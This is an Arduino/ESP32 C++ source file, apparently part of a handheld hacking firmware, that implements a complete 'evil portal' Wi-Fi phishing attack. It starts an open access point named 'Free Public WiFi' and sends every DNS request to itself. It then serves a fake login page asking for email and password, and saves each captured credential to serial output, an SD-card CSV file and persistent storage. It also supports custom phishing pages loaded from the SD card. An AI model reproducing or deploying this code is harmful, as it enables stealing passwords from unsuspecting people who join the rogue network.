#include <Arduino.h>
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <Preferences.h>
#include <SD.h>
#include <FS.h>
#include <cstring>
#include <ctime>

#include "radio/RadioManager.h"

namespace skull {

// DNS Server for captive portal
static DNSServer* dnsServer = nullptr;
static WebServer* webServer = nullptr;

// Portal state
static bool portalActive = false;
static char apSSID[33] = "Free Public WiFi";
static char apPassword[33] = "";
static bool passwordEnabled = false;
static char apIP[16] = "192.168.4.1";
static uint32_t clientCount = 0;
static uint32_t credCount = 0;
static char lastUser[64] = {0};
static bool sdCardAvailable = false;
static bool customHTMLActive = false;
static String customHTML = "";

// CSV file path
static const char* CSV_PATH = "/wifi/captures/evil_portal_creds.csv";
static const char* CUSTOM_HTML_PATH = "/wifi/html/evil.html";

// HTML template for captive portal
const char PORTAL_HTML[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width,initial-scale=1">
    <title>WiFi Login</title>
    <style>
        body{font-family:Arial,sans-serif;background:#f0f0f0;margin:0;padding:20px;text-align:center}
        .container{background:white;border-radius:8px;padding:30px;max-width:400px;margin:auto;box-shadow:0 2px 10px rgba(0,0,0,0.1)}
        h1{color:#333;margin-bottom:10px}
        .subtitle{color:#666;font-size:14px;margin-bottom:30px}
        input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box;font-size:16px}
        button{width:100%;background:#4CAF50;color:white;padding:14px;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
        button:hover{background:#45a049}
        .terms{font-size:11px;color:#999;margin-top:20px}
    </style>
</head>
<body>
    <div class="container">
        <h1>Welcome to WiFi</h1>
        <div class="subtitle">Please log in to continue</div>
        <form action="/post" method="POST">
            <input type="text" name="email" placeholder="Email or Username" required autocomplete="username">
            <input type="password" name="password" placeholder="Password" required autocomplete="current-password">
            <button type="submit">Connect</button>
        </form>
        <div class="terms">By connecting, you agree to our terms of service</div>
    </div>
</body>
</html>
)rawliteral";

const char SUCCESS_HTML[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width,initial-scale=1">
    <title>Connected</title>
    <style>
        body{font-family:Arial,sans-serif;background:#f0f0f0;margin:0;padding:20px;text-align:center}
        .container{background:white;border-radius:8px;padding:40px;max-width:400px;margin:auto;box-shadow:0 2px 10px rgba(0,0,0,0.1)}
        h1{color:#4CAF50;margin-bottom:20px}
        p{color:#666;line-height:1.6}
        .spinner{border:4px solid #f3f3f3;border-top:4px solid #4CAF50;border-radius:50%;width:50px;height:50px;animation:spin 1s linear infinite;margin:20px auto}
        @keyframes spin{0%{transform:rotate(0deg)}100%{transform:rotate(360deg)}}
    </style>
    <script>setTimeout(function(){window.location.href='/'},3000);</script>
</head>
<body>
    <div class="container">
        <h1>✓ Connected Successfully</h1>
        <p>You are now connected to the internet.</p>
        <div class="spinner"></div>
        <p style="font-size:12px;color:#999">Redirecting...</p>
    </div>
</body>
</html>
)rawliteral";

// Forward declarations
void saveCredentialsToSD(const String& email, const String& password);
bool loadCustomPortalHTML();

void handleRoot() {
  if (webServer) {
    if (customHTMLActive && customHTML.length() > 0) {
      webServer->send(200, "text/html", customHTML);
    } else {
      webServer->send(200, "text/html", PORTAL_HTML);
    }
  }
}

void saveCredentialsToSD(const String& email, const String& password) {
  if (!sdCardAvailable) {
    Serial.println("[EVIL PORTAL] NO SD CARD - Credentials not saved to file");
    return;
  }
  
  // Check if directory exists, create if needed
  if (!SD.exists("/wifi")) {
    if (!SD.mkdir("/wifi")) {
      Serial.println("[EVIL PORTAL] ERROR: Failed to create /wifi directory");
      return;
    }
  }
  
  if (!SD.exists("/wifi/captures")) {
    if (!SD.mkdir("/wifi/captures")) {
      Serial.println("[EVIL PORTAL] ERROR: Failed to create /wifi/captures directory");
      return;
    }
  }
  
  if (!SD.exists("/wifi/html")) {
    if (!SD.mkdir("/wifi/html")) {
      Serial.println("[EVIL PORTAL] ERROR: Failed to create /wifi/html directory");
      return;
    }
  }
  
  // Check if CSV file exists, create with header if not
  bool fileExists = SD.exists(CSV_PATH);
  File csvFile = SD.open(CSV_PATH, FILE_APPEND);
  
  if (!csvFile) {
    Serial.printf("[EVIL PORTAL] ERROR: Failed to open %s\n", CSV_PATH);
    return;
  }
  
  // Write CSV header if file is new
  if (!fileExists || csvFile.size() == 0) {
    csvFile.println("Timestamp,SSID,Email/Username,Password");
    Serial.printf("[EVIL PORTAL] Created new CSV file: %s\n", CSV_PATH);
  }
  
  // Get current timestamp (milliseconds since boot)
  unsigned long timestamp = millis();
  
  // Format: Timestamp,SSID,Email,Password
  // Escape quotes in fields by doubling them, wrap fields in quotes
  String escapedEmail = email;
  escapedEmail.replace("\"", "\"\"");
  String escapedPassword = password;
  escapedPassword.replace("\"", "\"\"");
  String escapedSSID = String(apSSID);
  escapedSSID.replace("\"", "\"\"");
  
  csvFile.printf("%lu,\"%s\",\"%s\",\"%s\"\n", 
                 timestamp,
                 escapedSSID.c_str(),
                 escapedEmail.c_str(), 
                 escapedPassword.c_str());
  
  csvFile.close();
  Serial.printf("[EVIL PORTAL] Saved to CSV: %s / %s\n", email.c_str(), password.c_str());
}

void handlePost() {
  if (webServer) {
    // Extract form data - look for any text/email and password fields
    String username = "";
    String password = "";
    
    // Try common field names
    if (webServer->hasArg("email")) username = webServer->arg("email");
    else if (webServer->hasArg("username")) username = webServer->arg("username");
    else if (webServer->hasArg("user")) username = webServer->arg("user");
    
    if (webServer->hasArg("password")) password = webServer->arg("password");
    else if (webServer->hasArg("pass")) password = webServer->arg("pass");
    
    // If we got any credentials, save them
    if (username.length() > 0 || password.length() > 0) {
      // Store credentials
      credCount++;
      std::snprintf(lastUser, sizeof(lastUser), "%s", username.c_str());
      
      // Log to serial
      Serial.printf("[EVIL PORTAL] Captured credentials: %s / %s\n", 
                    username.c_str(), password.c_str());
      
      // Save to SD card CSV
      saveCredentialsToSD(username, password);
      
      // Save to preferences (for persistence across reboots)
      Preferences prefs;
      prefs.begin("evilportal", false);
      prefs.putUInt("credCount", credCount);
      prefs.putString("lastUser", username);
      prefs.end();
    }
    
    // Return directly to the imported/default portal. This removes the
    // immutable second loading page while preserving the existing form,
    // capture, CSV, and captive-portal request flow.
    webServer->sendHeader("Location", "/", true);
    webServer->send(303, "text/plain", "");
  }
}

void handleNotFound() {
  // Redirect all requests to the portal page (captive portal behavior)
  if (webServer) {
    webServer->sendHeader("Location", "/", true);
    webServer->send(302, "text/plain", "");
  }
}

void initEvilPortal() {
  // Check SD card availability - don't re-initialize, just check if already mounted
  // SD.begin() would cause white screen issue by re-initializing the SD card
  sdCardAvailable = SD.exists("/");
  if (sdCardAvailable) {
    Serial.println("[EVIL PORTAL] SD card detected - credentials will be saved to CSV");
    // Try loading custom HTML from SD card
    loadCustomPortalHTML();
  } else {
    Serial.println("[EVIL PORTAL] NO SD CARD - credentials will only be logged to serial");
    customHTMLActive = false;
  }
  
  // Load saved SSID and password from preferences
  Preferences prefs;
  prefs.begin("evilportal", true);
  String savedSSID = prefs.getString("apName", "Free Public WiFi");
  passwordEnabled = prefs.getBool("pwdEnabled", false);
  String savedPassword = prefs.getString("apPassword", "");
  credCount = prefs.getUInt("credCount", 0);
  String savedUser = prefs.getString("lastUser", "");
  prefs.end();
  
  std::snprintf(apSSID, sizeof(apSSID), "%s", savedSSID.c_str());
  std::snprintf(apPassword, sizeof(apPassword), "%s", savedPassword.c_str());
  if (savedUser.length() > 0) {
    std::snprintf(lastUser, sizeof(lastUser), "%s", savedUser.c_str());
  }
  
  // Stop any existing WiFi connections
  if (!skull::radio::prepareWifi(false)) {
    Serial.println("[EVIL PORTAL] ERROR: Failed to prepare WiFi radio");
    return;
  }
  skull::radio::wifiStopSoftAP(true);
  skull::radio::wifiDisconnect(true, true);
  delay(100);
  
  // Create Access Point with or without password
  Serial.printf("[EVIL PORTAL] Starting AP: %s (Password: %s)\n", apSSID, passwordEnabled ? "ENABLED" : "DISABLED");
  bool apStarted;
  if (passwordEnabled && std::strlen(apPassword) >= 8) {
    apStarted = skull::radio::wifiStartSoftAP(apSSID, apPassword); // Secured network
  } else {
    apStarted = skull::radio::wifiStartSoftAP(apSSID, ""); // Open network (no password)
  }
  
  if (!apStarted) {
    Serial.println("[EVIL PORTAL] ERROR: Failed to start AP");
    return;
  }
  
  // Set static IP
  IPAddress local_IP(192, 168, 4, 1);
  IPAddress gateway(192, 168, 4, 1);
  IPAddress subnet(255, 255, 255, 0);
  
  if (!skull::radio::wifiConfigSoftAP(local_IP, gateway, subnet)) {
    Serial.println("[EVIL PORTAL] ERROR: Failed to configure AP");
    return;
  }
  
  std::snprintf(apIP, sizeof(apIP), "%s", local_IP.toString().c_str());
  
  // Start DNS Server (captive portal)
  dnsServer = new DNSServer();
  dnsServer->start(53, "*", local_IP); // Redirect all DNS requests to our IP
  
  // Start Web Server
  webServer = new WebServer(80);
  webServer->on("/", handleRoot);
  webServer->on("/post", HTTP_POST, handlePost);
  webServer->onNotFound(handleNotFound);
  webServer->begin();
  
  portalActive = true;
  clientCount = 0;
  
  Serial.printf("[EVIL PORTAL] Portal started at %s\n", apIP);
  Serial.println("[EVIL PORTAL] Captive portal ready");
}

void stopEvilPortal() {
  if (webServer) {
    webServer->stop();
    delete webServer;
    webServer = nullptr;
  }
  
  if (dnsServer) {
    dnsServer->stop();
    delete dnsServer;
    dnsServer = nullptr;
  }
  
  skull::radio::wifiStopSoftAP(true);
  portalActive = false;
  skull::radio::releaseWifi();
  
  Serial.printf("[EVIL PORTAL] Stopped (captured %lu credentials)\n", credCount);
}

bool isEvilPortalActive() {
  return portalActive;
}

void updateEvilPortal() {
  if (!portalActive) return;
  
  // Handle DNS requests (captive portal)
  if (dnsServer) {
    dnsServer->processNextRequest();
  }
  
  // Handle HTTP requests
  if (webServer) {
    webServer->handleClient();
  }
  
  // Update client count
  clientCount = skull::radio::wifiGetSoftAPStationNum();
  
  // Periodically check SD card status (every 5 seconds)
  static uint32_t lastSDCheck = 0;
  uint32_t now = millis();
  if (now - lastSDCheck >= 5000) {
    lastSDCheck = now;
    bool currentSDStatus = SD.exists("/");
    if (currentSDStatus != sdCardAvailable) {
      sdCardAvailable = currentSDStatus;
      Serial.printf("[EVIL PORTAL] SD card status changed: %s\n", 
                    sdCardAvailable ? "AVAILABLE" : "REMOVED");
    }
  }
}

const char* getEvilPortalSSID() {
  return apSSID;
}

uint32_t getEvilPortalClientCount() {
  return clientCount;
}

uint32_t getEvilPortalCredCount() {
  return credCount;
}

const char* getEvilPortalLastUser() {
  return lastUser;
}

const char* getEvilPortalIP() {
  return apIP;
}

bool isEvilPortalSDAvailable() {
  return sdCardAvailable;
}

void setEvilPortalSSID(const char* ssid) {
  if (ssid == nullptr || ssid[0] == '\0') return;
  
  std::snprintf(apSSID, sizeof(apSSID), "%s", ssid);
  
  // Save to preferences
  Preferences prefs;
  prefs.begin("evilportal", false);
  prefs.putString("apName", ssid);
  prefs.end();
  
  Serial.printf("[EVIL PORTAL] SSID changed to: %s\n", ssid);
}

bool loadCustomPortalHTML() {
  if (!SD.exists(CUSTOM_HTML_PATH)) {
    Serial.printf("[EVIL PORTAL] Custom HTML not found: %s\n", CUSTOM_HTML_PATH);
    
    // Try to create default template
    if (SD.exists("/wifi/html") || SD.mkdir("/wifi/html")) {
      File htmlFile = SD.open(CUSTOM_HTML_PATH, FILE_WRITE);
      if (htmlFile) {
        htmlFile.println("<!DOCTYPE html>");
        htmlFile.println("<html>");
        htmlFile.println("<head>");
        htmlFile.println("    <meta name=\"viewport\" content=\"width=device-width,initial-scale=1\">");
        htmlFile.println("    <title>WiFi Login</title>");
        htmlFile.println("    <style>");
        htmlFile.println("        body{font-family:Arial,sans-serif;background:#f0f0f0;margin:0;padding:20px;text-align:center}");
        htmlFile.println("        .container{background:white;border-radius:8px;padding:30px;max-width:400px;margin:auto;box-shadow:0 2px 10px rgba(0,0,0,0.1)}");
        htmlFile.println("        h1{color:#333;margin-bottom:30px}");
        htmlFile.println("        input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box;font-size:16px}");
        htmlFile.println("        button{width:100%;background:#4CAF50;color:white;padding:14px;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}");
        htmlFile.println("    </style>");
        htmlFile.println("</head>");
        htmlFile.println("<body>");
        htmlFile.println("    <div class=\"container\">");
        htmlFile.println("        <h1>WiFi Login</h1>");
        htmlFile.println("        <form action=\"/post\" method=\"POST\">");
        htmlFile.println("            <input type=\"text\" name=\"username\" placeholder=\"Username\" required>");
        htmlFile.println("            <input type=\"password\" name=\"password\" placeholder=\"Password\" required>");
        htmlFile.println("            <button type=\"submit\">Login</button>");
        htmlFile.println("        </form>");
        htmlFile.println("    </div>");
        htmlFile.println("</body>");
        htmlFile.println("</html>");
        htmlFile.close();
        Serial.printf("[EVIL PORTAL] Created default template at %s\n", CUSTOM_HTML_PATH);
      }
    }
    
    customHTMLActive = false;
    return false;
  }
  
  File htmlFile = SD.open(CUSTOM_HTML_PATH, FILE_READ);
  if (!htmlFile) {
    Serial.printf("[EVIL PORTAL] Failed to open custom HTML: %s\n", CUSTOM_HTML_PATH);
    customHTMLActive = false;
    return false;
  }
  
  // Read file contents
  customHTML = "";
  while (htmlFile.available()) {
    customHTML += (char)htmlFile.read();
  }
  htmlFile.close();
  
  if (customHTML.length() == 0) {
    Serial.println("[EVIL PORTAL] Custom HTML file is empty");
    customHTMLActive = false;
    return false;
  }
  
  customHTMLActive = true;
  Serial.printf("[EVIL PORTAL] Loaded custom HTML: %d bytes\n", customHTML.length());
  return true;
}

bool isCustomPortalHTMLActive() {
  return customHTMLActive;
}

void resetPortalHTMLToDefault() {
  customHTMLActive = false;
  customHTML = "";
  Serial.println("[EVIL PORTAL] Reset to default HTML");
}

bool isEvilPortalPasswordEnabled() {
  return passwordEnabled;
}

void setEvilPortalPasswordEnabled(bool enabled) {
  passwordEnabled = enabled;
  
  // Save to preferences
  Preferences prefs;
  prefs.begin("evilportal", false);
  prefs.putBool("pwdEnabled", enabled);
  prefs.end();
  
  Serial.printf("[EVIL PORTAL] Password protection %s\n", enabled ? "ENABLED" : "DISABLED");
}

const char* getEvilPortalPassword() {
  return apPassword;
}

void setEvilPortalPassword(const char* password) {
  if (password == nullptr) return;
  
  // Enforce 8-32 character limit
  size_t len = std::strlen(password);
  if (len < 8 || len > 32) {
    Serial.printf("[EVIL PORTAL] Password length invalid: %d (must be 8-32)\n", len);
    return;
  }
  
  std::snprintf(apPassword, sizeof(apPassword), "%s", password);
  
  // Save to preferences
  Preferences prefs;
  prefs.begin("evilportal", false);
  prefs.putString("apPassword", password);
  prefs.end();
  
  Serial.printf("[EVIL PORTAL] Password changed (%d characters)\n", len);
}

}  // namespace skull
